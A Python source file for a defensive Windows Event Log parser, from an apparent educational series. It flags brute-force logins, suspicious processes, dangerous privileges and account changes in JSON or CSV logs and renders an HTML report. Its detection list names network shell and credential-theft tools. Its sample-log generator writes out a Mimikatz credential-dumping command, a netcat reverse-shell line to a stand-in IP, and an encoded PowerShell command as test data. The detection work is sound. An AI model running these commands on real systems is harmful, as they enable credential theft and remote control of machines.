#!/usr/bin/env python3
"""
==============================================================
  PROJECT #48 — Windows Event Log Parser
  Windows security event analysis and detection
==============================================================

⚠️⚠️⚠️  ETHICAL WARNING  ⚠️⚠️⚠️
This tool is for EDUCATIONAL PURPOSES ONLY.
- Only analyze logs you own or have permission to analyze
- This is a cybersecurity learning tool

FEATURES:
- Parse Windows Event Logs (JSON/CSV format)
- Detect suspicious activity:
  - Failed logins (4625) - brute force
  - Successful logins (4624) - anomalous logins
  - Process creation (4688) - suspicious processes
  - Privilege escalation (4672) - special privileges
  - Account changes (4720, 4726) - user created/deleted
- HTML report with findings, timeline, recommendations

DEFENSES AGAINST WINDOWS ATTACKS:
1. Enable advanced audit policies
2. Monitor critical event IDs
3. Use SIEM for log aggregation
4. Implement least privilege
5. Enable PowerShell logging
6. Deploy EDR solutions
==============================================================

USAGE:
--------
  # Analyze Windows Event Log file (JSON)
  python windows_event_parser.py --file events.json
  
  # Analyze CSV format
  python windows_event_parser.py --file events.csv
  
  # Analyze directory of logs
  python windows_event_parser.py --dir logs/
  
  # Generate sample logs
  python windows_event_parser.py --generate-samples
  
  # With custom output
  python windows_event_parser.py --file events.json --output report.html
==============================================================

"""

import os
import sys
import json
import csv
import re
from datetime import datetime, timedelta
from collections import defaultdict, Counter
from pathlib import Path

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        RED=''; GREEN=''; YELLOW=''; BLUE=''; CYAN=''; MAGENTA=''; WHITE=''
        LIGHTBLACK_EX=''; LIGHTRED_EX=''; LIGHTGREEN_EX=''; LIGHTYELLOW_EX=''
        LIGHTBLUE_EX=''; LIGHTMAGENTA_EX=''; LIGHTCYAN_EX=''
    class Style:
        BRIGHT=''; DIM=''; RESET_ALL=''

class Colors:
    HEADER = Fore.CYAN + Style.BRIGHT
    OKBLUE = Fore.BLUE + Style.BRIGHT
    OKGREEN = Fore.GREEN + Style.BRIGHT
    WARNING = Fore.YELLOW + Style.BRIGHT
    FAIL = Fore.RED + Style.BRIGHT
    ENDC = Style.RESET_ALL
    BOLD = Style.BRIGHT
    DIM = Fore.LIGHTBLACK_EX
    MAGENTA = Fore.MAGENTA + Style.BRIGHT
    RED = Fore.RED + Style.BRIGHT
    YELLOW = Fore.YELLOW + Style.BRIGHT
    GREEN = Fore.GREEN + Style.BRIGHT
    CYAN = Fore.CYAN + Style.BRIGHT

# Suspicious process names for detection
SUSPICIOUS_PROCESSES = [
    'mimikatz', 'nc.exe', 'netcat', 'ncat', 'psexec',
    'powershell -enc', 'powershell -e', 'cmd /c', 'wmic',
    'rundll32', 'regsvr32', 'mshta', 'certutil', 'bitsadmin',
    'curl', 'wget', 'whoami', 'net user', 'net localgroup'
]

class WindowsEventParser:
    def __init__(self, output_file="windows_events_report.html", verbose=False):
        self.output_file = output_file
        self.verbose = verbose
        self.events = []
        self.findings = []
        self.timeline = []
        self.event_counts = Counter()
        self.failed_logins = defaultdict(list)
        self.successful_logins = defaultdict(list)
        self.privilege_events = []
        self.account_changes = []
        
    def banner(self):
        print(f"\n{Colors.HEADER}{'='*80}{Colors.ENDC}")
        print(f"{Colors.HEADER}  PROJECT #48 — Windows Event Log Parser{Colors.ENDC}")
        print(f"{Colors.OKBLUE}  Windows security event analysis and detection{Colors.ENDC}")
        print(f"{Colors.HEADER}{'='*80}{Colors.ENDC}\n")
        
        print(f"{Colors.RED}⚠️⚠️⚠️  ETHICAL WARNING  ⚠️⚠️⚠️{Colors.ENDC}")
        print(f"{Colors.YELLOW}Only analyze logs you own or have permission to analyze.{Colors.ENDC}\n")
    
    def parse_json_file(self, filepath):
        """Parse JSON format Windows Event Logs"""
        try:
            with open(filepath, 'r') as f:
                data = json.load(f)
            
            if isinstance(data, list):
                events = data
            elif 'Events' in data:
                events = data['Events']
            elif 'records' in data:
                events = data['records']
            else:
                events = [data]
            
            for event in events:
                self.events.append(event)
                event_id = event.get('EventID', event.get('event_id', event.get('eventCode', '')))
                self.event_counts[str(event_id)] += 1
            
            print(f"{Colors.OKGREEN}[+] Loaded {len(events)} events from {filepath}{Colors.ENDC}")
            return True
            
        except Exception as e:
            print(f"{Colors.FAIL}[-] Failed to parse {filepath}: {e}{Colors.ENDC}")
            return False
    
    def parse_csv_file(self, filepath):
        """Parse CSV format Windows Event Logs"""
        try:
            with open(filepath, 'r') as f:
                reader = csv.DictReader(f)
                events = list(reader)
            
            for event in events:
                self.events.append(event)
                event_id = event.get('EventID', event.get('event_id', event.get('EventCode', '')))
                self.event_counts[str(event_id)] += 1
            
            print(f"{Colors.OKGREEN}[+] Loaded {len(events)} events from {filepath}{Colors.ENDC}")
            return True
            
        except Exception as e:
            print(f"{Colors.FAIL}[-] Failed to parse {filepath}: {e}{Colors.ENDC}")
            return False
    
    def parse_file(self, filepath):
        """Parse a Windows Event Log file based on extension"""
        print(f"{Colors.OKBLUE}[*] Parsing: {filepath}{Colors.ENDC}")
        
        if filepath.endswith('.json'):
            return self.parse_json_file(filepath)
        elif filepath.endswith('.csv'):
            return self.parse_csv_file(filepath)
        else:
            # Try JSON first
            if self.parse_json_file(filepath):
                return True
            return self.parse_csv_file(filepath)
    
    def parse_directory(self, dirpath):
        """Parse all event logs in a directory"""
        print(f"{Colors.OKBLUE}[*] Scanning directory: {dirpath}{Colors.ENDC}")
        
        files = list(Path(dirpath).glob('*.json')) + list(Path(dirpath).glob('*.csv'))
        
        if not files:
            print(f"{Colors.WARNING}[!] No JSON or CSV files found in {dirpath}{Colors.ENDC}")
            return False
        
        print(f"{Colors.OKGREEN}[+] Found {len(files)} log files{Colors.ENDC}")
        
        for file in files:
            self.parse_file(str(file))
        return True
    
    def generate_sample_logs(self):
        """Generate sample Windows Event Logs with suspicious activity"""
        print(f"{Colors.OKBLUE}[*] Generating sample Windows Event Logs...{Colors.ENDC}")

        samples_dir = "sample_windows_events"
        os.makedirs(samples_dir, exist_ok=True)

        base_time = datetime.now() - timedelta(hours=2)

        events = []

        # Failed logins (4625) - brute force
        for i in range(8):
            events.append({
                "EventID": 4625,
                "TimeCreated": (base_time + timedelta(minutes=i)).isoformat(),
                "Computer": "DC01.corp.local",
                "SubjectUserName": "SYSTEM",
                "TargetUserName": "administrator",
                "IpAddress": "10.0.0.50",
                "Status": "0xC000006D",
                "LogonType": 3,
                "Message": "An account failed to log on"
            })

        # Successful logins (4624)
        for i in range(3):
            events.append({
                "EventID": 4624,
                "TimeCreated": (base_time + timedelta(minutes=i*5 + 10)).isoformat(),
                "Computer": "WS01.corp.local",
                "SubjectUserName": "john.doe",
                "TargetUserName": "john.doe",
                "IpAddress": "192.168.1.100",
                "LogonType": 2,
                "Message": "An account was successfully logged on"
            })

        # Suspicious process creation (4688)
        suspicious_procs = [
            ("mimikatz.exe", "C:\\Tools\\mimikatz.exe privilege::debug sekurlsa::logonpasswords"),
            ("nc.exe", "nc.exe -e cmd.exe 10.0.0.50 4444"),
            ("powershell.exe", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==")
        ]

        for i, (proc_name, cmd_line) in enumerate(suspicious_procs):
            events.append({
                "EventID": 4688,
                "TimeCreated": (base_time + timedelta(minutes=i*3 + 20)).isoformat(),
                "Computer": "WS01.corp.local",
                "SubjectUserName": "admin",
                "NewProcessName": f"C:\\Windows\\System32\\{proc_name}",
                "CommandLine": cmd_line,
                "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
                "Message": f"A new process has been created: {proc_name}"
            })

        # Privilege escalation (4672)
        events.append({
            "EventID": 4672,
            "TimeCreated": (base_time + timedelta(minutes=35)).isoformat(),
            "Computer": "DC01.corp.local",
            "SubjectUserName": "admin",
            "Privileges": "SeDebugPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege",
            "Message": "Special privileges assigned to new logon"
        })

        # Account changes (4720 - created, 4726 - deleted)
        events.append({
            "EventID": 4720,
            "TimeCreated": (base_time + timedelta(minutes=40)).isoformat(),
            "Computer": "DC01.corp.local",
            "SubjectUserName": "admin",
            "TargetUserName": "backdoor_user",
            "Message": "A user account was created"
        })

        events.append({
            "EventID": 4726,
            "TimeCreated": (base_time + timedelta(minutes=45)).isoformat(),
            "Computer": "DC01.corp.local",
            "SubjectUserName": "admin",
            "TargetUserName": "temp_user",
            "Message": "A user account was deleted"
        })

        # Save as JSON
        json_file = f"{samples_dir}/windows_events.json"
        with open(json_file, 'w') as f:
            json.dump(events, f, indent=2)

        # Save as CSV - FIXED: Use all possible field names
        csv_file = f"{samples_dir}/windows_events.csv"

        # Define all possible field names (union of all keys)
        all_fields = set()
        for event in events:
            all_fields.update(event.keys())
        all_fields = sorted(list(all_fields))

        with open(csv_file, 'w', newline='') as f:
            writer = csv.DictWriter(f, fieldnames=all_fields)
            writer.writeheader()
            writer.writerows(events)

        print(f"{Colors.OKGREEN}[+] Sample logs saved to {samples_dir}/{Colors.ENDC}")
        print(f"{Colors.DIM}[*] Files: windows_events.json, windows_events.csv{Colors.ENDC}")
        print(f"{Colors.DIM}[*] Events include: 4625 (brute force), 4624 (logins), 4688 (suspicious procs), 4672 (privileges), 4720/4726 (accounts){Colors.ENDC}")
        return True
    
    def detect_failed_logins(self):
        """Detect brute force attacks (Event ID 4625)"""
        print(f"{Colors.OKBLUE}[*] Detecting failed logins (brute force)...{Colors.ENDC}")
        
        findings = []
        failed_events = []
        
        for event in self.events:
            event_id = str(event.get('EventID', event.get('event_id', '')))
            if event_id == '4625':
                failed_events.append(event)
        
        if not failed_events:
            print(f"{Colors.OKGREEN}[✓] No failed login events found{Colors.ENDC}")
            return findings
        
        # Group by target user and source IP
        grouped = defaultdict(list)
        for event in failed_events:
            user = event.get('TargetUserName', event.get('target_user', 'Unknown'))
            ip = event.get('IpAddress', event.get('ip_address', 'Unknown'))
            key = f"{user}:{ip}"
            grouped[key].append(event)
        
        for key, events in grouped.items():
            if len(events) >= 5:
                user, ip = key.split(':', 1)
                finding = {
                    'type': 'BRUTE_FORCE',
                    'severity': 'HIGH',
                    'title': f'Brute Force Attack Detected',
                    'description': f'{len(events)} failed login attempts for user "{user}" from IP {ip}',
                    'user': user,
                    'source_ip': ip,
                    'count': len(events),
                    'timestamp': events[0].get('TimeCreated', ''),
                    'event_id': '4625'
                }
                findings.append(finding)
                self.findings.append(finding)
                self.failed_logins[key] = events
        
        if findings:
            print(f"{Colors.FAIL}[!] Found {len(findings)} brute force attacks{Colors.ENDC}")
        else:
            print(f"{Colors.OKGREEN}[✓] No brute force attacks detected{Colors.ENDC}")
        
        return findings
    
    def detect_successful_logins(self):
        """Detect anomalous successful logins (Event ID 4624)"""
        print(f"{Colors.OKBLUE}[*] Detecting anomalous successful logins...{Colors.ENDC}")
        
        findings = []
        success_events = []
        
        for event in self.events:
            event_id = str(event.get('EventID', event.get('event_id', '')))
            if event_id == '4624':
                success_events.append(event)
        
        if not success_events:
            print(f"{Colors.OKGREEN}[✓] No successful login events found{Colors.ENDC}")
            return findings
        
        # Check for unusual logon types
        unusual_logons = []
        for event in success_events:
            logon_type = event.get('LogonType', event.get('logon_type', ''))
            user = event.get('TargetUserName', event.get('target_user', 'Unknown'))
            ip = event.get('IpAddress', event.get('ip_address', 'Unknown'))
            
            # Type 3 = Network, Type 10 = RemoteInteractive
            if str(logon_type) in ['3', '10'] and ip and ip != '-':
                finding = {
                    'type': 'REMOTE_LOGIN',
                    'severity': 'MEDIUM',
                    'title': f'Remote Login Detected',
                    'description': f'Remote login for user "{user}" from IP {ip} (LogonType: {logon_type})',
                    'user': user,
                    'source_ip': ip,
                    'timestamp': event.get('TimeCreated', ''),
                    'event_id': '4624'
                }
                findings.append(finding)
                self.findings.append(finding)
        
        if findings:
            print(f"{Colors.FAIL}[!] Found {len(findings)} anomalous logins{Colors.ENDC}")
        else:
            print(f"{Colors.OKGREEN}[✓] No anomalous logins detected{Colors.ENDC}")
        
        return findings
    
    def detect_suspicious_processes(self):
        """Detect suspicious process creation (Event ID 4688)"""
        print(f"{Colors.OKBLUE}[*] Detecting suspicious processes...{Colors.ENDC}")
        
        findings = []
        
        for event in self.events:
            event_id = str(event.get('EventID', event.get('event_id', '')))
            if event_id == '4688':
                process_name = event.get('NewProcessName', event.get('process_name', ''))
                command_line = event.get('CommandLine', event.get('command_line', ''))
                user = event.get('SubjectUserName', event.get('user', 'Unknown'))
                
                # Check against suspicious process list
                is_suspicious = False
                matched_pattern = ''
                
                for pattern in SUSPICIOUS_PROCESSES:
                    if pattern.lower() in process_name.lower() or pattern.lower() in command_line.lower():
                        is_suspicious = True
                        matched_pattern = pattern
                        break
                
                if is_suspicious:
                    finding = {
                        'type': 'SUSPICIOUS_PROCESS',
                        'severity': 'HIGH',
                        'title': f'Suspicious Process Created',
                        'description': f'Process "{process_name}" created by "{user}" (matched: {matched_pattern})',
                        'user': user,
                        'process': process_name,
                        'command_line': command_line,
                        'matched': matched_pattern,
                        'timestamp': event.get('TimeCreated', ''),
                        'event_id': '4688'
                    }
                    findings.append(finding)
                    self.findings.append(finding)
        
        if findings:
            print(f"{Colors.FAIL}[!] Found {len(findings)} suspicious processes{Colors.ENDC}")
        else:
            print(f"{Colors.OKGREEN}[✓] No suspicious processes detected{Colors.ENDC}")
        
        return findings
    
    def detect_privilege_escalation(self):
        """Detect privilege escalation (Event ID 4672)"""
        print(f"{Colors.OKBLUE}[*] Detecting privilege escalation...{Colors.ENDC}")
        
        findings = []
        
        for event in self.events:
            event_id = str(event.get('EventID', event.get('event_id', '')))
            if event_id == '4672':
                user = event.get('SubjectUserName', event.get('user', 'Unknown'))
                privileges = event.get('Privileges', event.get('privileges', ''))
                
                # Check for dangerous privileges
                dangerous_privs = ['SeDebugPrivilege', 'SeBackupPrivilege', 'SeRestorePrivilege', 'SeTakeOwnershipPrivilege']
                found_privs = [p for p in dangerous_privs if p in privileges]
                
                if found_privs:
                    severity = 'CRITICAL' if 'SeDebugPrivilege' in found_privs else 'HIGH'
                    finding = {
                        'type': 'PRIVILEGE_ESCALATION',
                        'severity': severity,
                        'title': f'Dangerous Privileges Assigned',
                        'description': f'User "{user}" assigned dangerous privileges: {", ".join(found_privs)}',
                        'user': user,
                        'privileges': found_privs,
                        'timestamp': event.get('TimeCreated', ''),
                        'event_id': '4672'
                    }
                    findings.append(finding)
                    self.findings.append(finding)
                    self.privilege_events.append(event)
        
        if findings:
            print(f"{Colors.FAIL}[!] Found {len(findings)} privilege escalation events{Colors.ENDC}")
        else:
            print(f"{Colors.OKGREEN}[✓] No privilege escalation detected{Colors.ENDC}")
        
        return findings
    
    def detect_account_changes(self):
        """Detect account changes (Event IDs 4720, 4726)"""
        print(f"{Colors.OKBLUE}[*] Detecting account changes...{Colors.ENDC}")
        
        findings = []
        
        for event in self.events:
            event_id = str(event.get('EventID', event.get('event_id', '')))
            
            if event_id in ['4720', '4726', '4728', '4732', '4740']:
                action = {
                    '4720': 'User account created',
                    '4726': 'User account deleted',
                    '4728': 'User added to privileged group',
                    '4732': 'User added to security group',
                    '4740': 'User account locked out'
                }.get(event_id, 'Account change')
                
                user = event.get('SubjectUserName', event.get('user', 'Unknown'))
                target = event.get('TargetUserName', event.get('target_user', 'Unknown'))
                
                severity = 'HIGH' if event_id in ['4720', '4728'] else 'MEDIUM'
                
                finding = {
                    'type': 'ACCOUNT_CHANGE',
                    'severity': severity,
                    'title': action,
                    'description': f'{action}: target "{target}" by "{user}"',
                    'user': user,
                    'target_user': target,
                    'timestamp': event.get('TimeCreated', ''),
                    'event_id': event_id
                }
                findings.append(finding)
                self.findings.append(finding)
                self.account_changes.append(event)
        
        if findings:
            print(f"{Colors.FAIL}[!] Found {len(findings)} account changes{Colors.ENDC}")
        else:
            print(f"{Colors.OKGREEN}[✓] No suspicious account changes detected{Colors.ENDC}")
        
        return findings
    
    def build_timeline(self):
        """Build timeline of events"""
        print(f"{Colors.OKBLUE}[*] Building timeline...{Colors.ENDC}")
        
        for finding in self.findings:
            self.timeline.append({
                'timestamp': finding.get('timestamp', ''),
                'type': finding.get('type', ''),
                'description': finding.get('description', ''),
                'severity': finding.get('severity', 'LOW'),
                'user': finding.get('user', 'Unknown'),
                'event_id': finding.get('event_id', '')
            })
        
        # Sort by timestamp
        self.timeline.sort(key=lambda x: x['timestamp'] if x['timestamp'] else '')
        print(f"{Colors.OKGREEN}[+] Timeline built with {len(self.timeline)} events{Colors.ENDC}")
    
    def generate_report(self):
        """Generate HTML report"""
        print(f"\n{Colors.OKBLUE}[*] Generating HTML report...{Colors.ENDC}")
        
        total_findings = len(self.findings)
        
        # Count by severity
        critical = [f for f in self.findings if f.get('severity') == 'CRITICAL']
        high = [f for f in self.findings if f.get('severity') == 'HIGH']
        medium = [f for f in self.findings if f.get('severity') == 'MEDIUM']
        low = [f for f in self.findings if f.get('severity') == 'LOW']
        
        html = f"""<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Windows Event Log Analysis Report</title>
    <style>
        body {{font-family:'Segoe UI',sans-serif;background:#1a1a2e;color:#e0e0e0;padding:20px;}}
        .container {{max-width:1200px;margin:0 auto;}}
        .header {{background:linear-gradient(135deg,#16213e,#0f3460);padding:30px;border-radius:10px;margin-bottom:20px;}}
        .header h1 {{color:#00d4ff;}}
        .header .warning {{color:#ff4444;font-weight:bold;}}
        .section {{background:#2d2d44;padding:20px;border-radius:10px;margin:15px 0;}}
        .section h2 {{color:#00d4ff;border-bottom:1px solid #3d3d5a;padding-bottom:10px;}}
        .stats {{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:15px;margin:20px 0;}}
        .stat-card {{background:#2d2d44;padding:20px;border-radius:10px;text-align:center;}}
        .stat-card .number {{font-size:32px;font-weight:bold;color:#00d4ff;}}
        .stat-card .label {{color:#888;font-size:12px;margin-top:5px;}}
        .stat-card.critical .number {{color:#ff0040;}}
        .stat-card.high .number {{color:#ff4444;}}
        .stat-card.medium .number {{color:#ffa500;}}
        .stat-card.low .number {{color:#4a90d9;}}
        .finding {{background:#2d2d44;padding:15px;margin:10px 0;border-radius:8px;border-left:4px solid #ffa500;}}
        .finding.critical {{border-color:#ff0040;}}
        .finding.high {{border-color:#ff4444;}}
        .finding.medium {{border-color:#ffa500;}}
        .finding.low {{border-color:#4a90d9;}}
        .finding .type {{color:#00d4ff;font-weight:bold;}}
        .finding .sev {{font-weight:bold;}}
        .sev-critical {{color:#ff0040;}}
        .sev-high {{color:#ff4444;}}
        .sev-medium {{color:#ffa500;}}
        .sev-low {{color:#4a90d9;}}
        .finding .details {{color:#ccc;}}
        .timeline {{background:#1a1a3e;padding:10px;border-radius:4px;margin:5px 0;}}
        .timeline .event {{padding:5px;border-left:3px solid #ffa500;margin:3px 0;}}
        .timeline .event.critical {{border-color:#ff0040;}}
        .timeline .event.high {{border-color:#ff4444;}}
        .timeline .event.medium {{border-color:#ffa500;}}
        .table {{width:100%;border-collapse:collapse;}}
        .table th {{color:#00d4ff;text-align:left;padding:10px;border-bottom:1px solid #3d3d5a;}}
        .table td {{padding:10px;border-bottom:1px solid #2d2d44;}}
        .defense {{background:#0f3460;padding:15px;border-radius:8px;margin-top:20px;}}
        .defense h3 {{color:#00d4ff;}}
        .defense td {{color:#ccc;padding:5px;}}
        .event-id {{font-family:monospace;background:#1a1a3e;padding:2px 8px;border-radius:4px;font-size:12px;}}
    </style>
</head>
<body>
<div class="container">
    <div class="header">
        <h1>🪟 Windows Event Log Analysis Report</h1>
        <p class="warning">⚠️ EDUCATIONAL USE ONLY ⚠️</p>
        <p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
        <p>Total Events: {len(self.events)} | Findings: {total_findings}</p>
    </div>
    
    <div class="stats">
        <div class="stat-card">
            <div class="number">{len(self.events)}</div>
            <div class="label">Total Events</div>
        </div>
        <div class="stat-card critical">
            <div class="number">{len(critical)}</div>
            <div class="label">Critical</div>
        </div>
        <div class="stat-card high">
            <div class="number">{len(high)}</div>
            <div class="label">High</div>
        </div>
        <div class="stat-card medium">
            <div class="number">{len(medium)}</div>
            <div class="label">Medium</div>
        </div>
        <div class="stat-card low">
            <div class="number">{len(low)}</div>
            <div class="label">Low</div>
        </div>
    </div>
    
    <div class="section">
        <h2>📊 Detection Summary</h2>
        <table class="table">
            <tr>
                <th>Event ID</th>
                <th>Description</th>
                <th>Findings</th>
                <th>Severity</th>
            </tr>
            <tr>
                <td><span class="event-id">4625</span></td>
                <td>Failed Logons</td>
                <td>{len([f for f in self.findings if f.get('event_id') == '4625'])}</td>
                <td style="color:#ff4444;">HIGH</td>
            </tr>
            <tr>
                <td><span class="event-id">4624</span></td>
                <td>Successful Logons</td>
                <td>{len([f for f in self.findings if f.get('event_id') == '4624'])}</td>
                <td style="color:#ffa500;">MEDIUM</td>
            </tr>
            <tr>
                <td><span class="event-id">4688</span></td>
                <td>Process Creation</td>
                <td>{len([f for f in self.findings if f.get('event_id') == '4688'])}</td>
                <td style="color:#ff4444;">HIGH</td>
            </tr>
            <tr>
                <td><span class="event-id">4672</span></td>
                <td>Special Privileges</td>
                <td>{len([f for f in self.findings if f.get('event_id') == '4672'])}</td>
                <td style="color:#ff0040;">CRITICAL</td>
            </tr>
            <tr>
                <td><span class="event-id">4720/4726</span></td>
                <td>Account Changes</td>
                <td>{len([f for f in self.findings if f.get('event_id') in ['4720', '4726']])}</td>
                <td style="color:#ff4444;">HIGH</td>
            </tr>
        </table>
    </div>
    
    <div class="section">
        <h2>⚠️ Findings</h2>"""
        
        for finding in self.findings:
            sev_class = finding.get('severity', 'low').lower()
            html += f"""
        <div class="finding {sev_class}">
            <div>
                <span class="type">{finding.get('title', 'Unknown')}</span>
                <span class="sev sev-{sev_class}">[{finding.get('severity', 'LOW')}]</span>
                <span class="event-id">Event ID: {finding.get('event_id', 'N/A')}</span>
            </div>
            <div class="details">{finding.get('description', '')}</div>
            <div style="font-size:12px;color:#888;">
                User: {finding.get('user', 'Unknown')} | 
                Time: {finding.get('timestamp', 'N/A')}
                {f" | Target: {finding.get('target_user', '')}" if finding.get('target_user') else ''}
            </div>
        </div>"""
        
        html += """
    </div>
    
    <div class="section">
        <h2>📅 Timeline</h2>"""
        
        for event in self.timeline:
            sev_class = event.get('severity', 'low').lower()
            html += f"""
        <div class="timeline">
            <div class="event {sev_class}">
                <strong>[{event.get('type', 'UNKNOWN')}]</strong> 
                {event.get('description', '')}
                <span style="color:#888;font-size:11px;">
                    | User: {event.get('user', 'Unknown')} | Event ID: {event.get('event_id', 'N/A')}
                </span>
            </div>
        </div>"""
        
        html += """
    </div>
    
    <div class="section defense">
        <h3>🛡️ Defenses Against Windows Attacks</h3>
        <table>
            <tr><th>Defense</th><th>Description</th></tr>
            <tr><td>Advanced Audit Policies</td><td>Enable detailed logging for critical events</td></tr>
            <tr><td>Monitor Critical Event IDs</td><td>Focus on 4625, 4624, 4688, 4672, 4720, 4726</td></tr>
            <tr><td>SIEM Integration</td><td>Centralize log collection and analysis</td></tr>
            <tr><td>Least Privilege</td><td>Minimize administrative rights</td></tr>
            <tr><td>PowerShell Logging</td><td>Enable script block and module logging</td></tr>
            <tr><td>EDR Solutions</td><td>Deploy endpoint detection and response</td></tr>
        </table>
    </div>
    
    <div style="text-align:center;color:#666;margin-top:30px;font-size:12px;">
        <p>Generated by Windows Event Log Parser | 100 Ethical Hacking Projects</p>
        <p>⚠️ For Educational Purposes Only ⚠️</p>
    </div>
</div>
</body>
</html>"""
        
        with open(self.output_file, 'w', encoding='utf-8') as f:
            f.write(html)
        
        print(f"{Colors.OKGREEN}[+] Report saved to {self.output_file}{Colors.ENDC}")
    
    def print_summary(self):
        """Print summary to terminal"""
        print(f"\n{Colors.HEADER}{'='*80}{Colors.ENDC}")
        print(f"{Colors.BOLD}  WINDOWS EVENT ANALYSIS SUMMARY{Colors.ENDC}")
        print(f"{Colors.HEADER}{'='*80}{Colors.ENDC}")
        print(f"{Colors.OKGREEN}Total Events: {len(self.events)}{Colors.ENDC}")
        print(f"{Colors.FAIL}Findings: {len(self.findings)}{Colors.ENDC}")
        
        if self.event_counts:
            print(f"\n{Colors.BOLD}Event ID Distribution:{Colors.ENDC}")
            for event_id, count in self.event_counts.most_common(10):
                print(f"  {Colors.CYAN}{event_id}{Colors.ENDC}: {count}")
        
        print(f"{Colors.HEADER}{'='*80}{Colors.ENDC}\n")
    
    def run(self, target):
        """Main execution"""
        self.banner()
        
        if os.path.isdir(target):
            self.parse_directory(target)
        elif os.path.isfile(target):
            self.parse_file(target)
        else:
            print(f"{Colors.FAIL}[-] Target not found: {target}{Colors.ENDC}")
            return
        
        if not self.events:
            print(f"{Colors.WARNING}[!] No events loaded{Colors.ENDC}")
            return
        
        print(f"\n{Colors.HEADER}{'='*80}{Colors.ENDC}")
        print(f"{Colors.BOLD}  RUNNING DETECTIONS{Colors.ENDC}")
        print(f"{Colors.HEADER}{'='*80}{Colors.ENDC}\n")
        
        self.detect_failed_logins()
        self.detect_successful_logins()
        self.detect_suspicious_processes()
        self.detect_privilege_escalation()
        self.detect_account_changes()
        
        self.build_timeline()
        self.generate_report()
        self.print_summary()

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description="Windows Event Log Parser")
    parser.add_argument("--file", help="Windows Event Log file (JSON/CSV)")
    parser.add_argument("--dir", help="Directory of log files")
    parser.add_argument("--output", default="windows_events_report.html", help="HTML report file")
    parser.add_argument("--generate-samples", action="store_true", help="Generate sample logs")
    
    args = parser.parse_args()
    
    parser_obj = WindowsEventParser(output_file=args.output)
    
    if args.generate_samples:
        parser_obj.generate_sample_logs()
        return
    
    if not args.file and not args.dir:
        print(f"{Colors.WARNING}[!] Please specify --file or --dir{Colors.ENDC}")
        sys.exit(1)
    
    target = args.file if args.file else args.dir
    
    parser_obj.run(target)

if __name__ == "__main__":
    main()
